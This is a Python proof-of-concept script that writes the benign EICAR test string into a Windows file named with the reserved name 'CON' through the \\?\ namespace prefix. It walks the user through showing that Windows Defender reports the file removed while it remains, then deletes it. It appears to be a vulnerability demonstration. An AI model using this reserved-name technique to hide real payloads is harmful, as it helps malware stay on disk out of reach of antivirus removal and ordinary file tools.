#!/usr/bin/env python3

import os
import sys
import time
import getpass

def get_target_path():
    username = getpass.getuser()
    reserved_name = "CON"
    normal_path = os.path.join("C:\\", "Users", username, "Desktop", reserved_name)
    nt_namespace_path = "\\\\?\\" + normal_path
    return normal_path, nt_namespace_path

def create_reserved_file(nt_path):
    try:
        with open(nt_path, "wb") as f:
            f.write(b"")
        print(f"[+] Reserved file created: {nt_path}")
        return True
    except Exception as e:
        print(f"[-] Error creating file: {e}")
        return False

def write_eicar(nt_path):
    eicar_string = b'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
    try:
        with open(nt_path, "wb") as f:
            f.write(eicar_string)
        print("[+] EICAR string written successfully.")
        return True
    except Exception as e:
        print(f"[-] Error writing EICAR: {e}")
        return False

def check_visibility(normal_path, nt_path):
    print("\nChecking file visibility")
    normal_exists = os.path.exists(normal_path)
    nt_exists = os.path.exists(nt_path)
    if normal_exists:
        print(f"  Normal path ({normal_path}) -> EXISTS (unexpected)")
    else:
        print(f"  Normal path ({normal_path}) -> NOT EXISTS (expected)")
    if nt_exists:
        print(f"  NT namespace path ({nt_path}) -> EXISTS (correct)")
    else:
        print(f"  NT namespace path ({nt_path}) -> NOT EXISTS (error)")
    return normal_exists, nt_exists

def attempt_normal_deletion(normal_path):
    print("\nAttempting deletion with normal path (without \\?\\)")
    try:
        os.remove(normal_path)
        print("  [!!!] File deleted with normal path! (anomalous)")
        return True
    except FileNotFoundError:
        print("  [*] File not found via normal path (expected behavior).")
        return False
    except Exception as e:
        print(f"  [-] Unexpected error: {e}")
        return False

def delete_with_nt_namespace(nt_path):
    print("\nDeleting correctly with NT namespace prefix")
    try:
        os.remove(nt_path)
        print(f"  [+] File deleted: {nt_path}")
        if not os.path.exists(nt_path):
            print("  [+] Verified: file no longer exists on disk.")
        else:
            print("  [-] File still exists after deletion!")
        return True
    except Exception as e:
        print(f"  [-] Error deleting with NT namespace: {e}")
        return False

def defender_instructions():
    print("\nWindows Defender expected behavior")
    print("1. In a few seconds, Defender should detect the EICAR file.")
    print("2. Open Windows Security -> Virus & threat protection.")
    print("3. Click 'Protection history'.")
    print("4. Look for an alert about 'EICAR' or 'Trojan:Win32/ConAtt.SE'.")
    print("5. Click 'Remove'.")
    print("   [CRITICAL] Removal will appear successful, BUT THE FILE REMAINS!")
    print("6. Rerun visibility check to confirm persistence.")
    print("\n[*] Script will continue automatically after you press Enter.")
    input("Press Enter to continue after verifying Defender behavior...")

def main():
    normal_path, nt_path = get_target_path()
    print(f"Normal path:       {normal_path}")
    print(f"NT namespace path: {nt_path}\n")
    if not create_reserved_file(nt_path):
        sys.exit(1)
    if not write_eicar(nt_path):
        sys.exit(1)
    check_visibility(normal_path, nt_path)
    attempt_normal_deletion(normal_path)
    defender_instructions()
    delete_with_nt_namespace(nt_path)
    print("\n[*] PoC finished. If the file was deleted, the system is clean.")

if __name__ == "__main__":
    main()
